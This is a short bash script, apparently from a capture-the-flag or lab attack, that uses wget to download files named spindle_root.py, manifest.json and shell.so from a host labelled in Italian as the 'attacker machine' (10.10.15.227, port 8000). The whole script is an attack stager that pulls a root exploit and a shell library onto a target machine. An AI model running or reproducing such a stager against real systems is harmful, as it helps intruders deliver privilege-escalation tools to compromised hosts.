#!/bin/bash

macchina_attaccante="10.10.15.227"
porta=8000

server_attaccante="http://$macchina_attaccante:$porta"

wget $server_attaccante/spindle_root.py
wget $server_attaccante/manifest.json
wget $server_attaccante/shell.so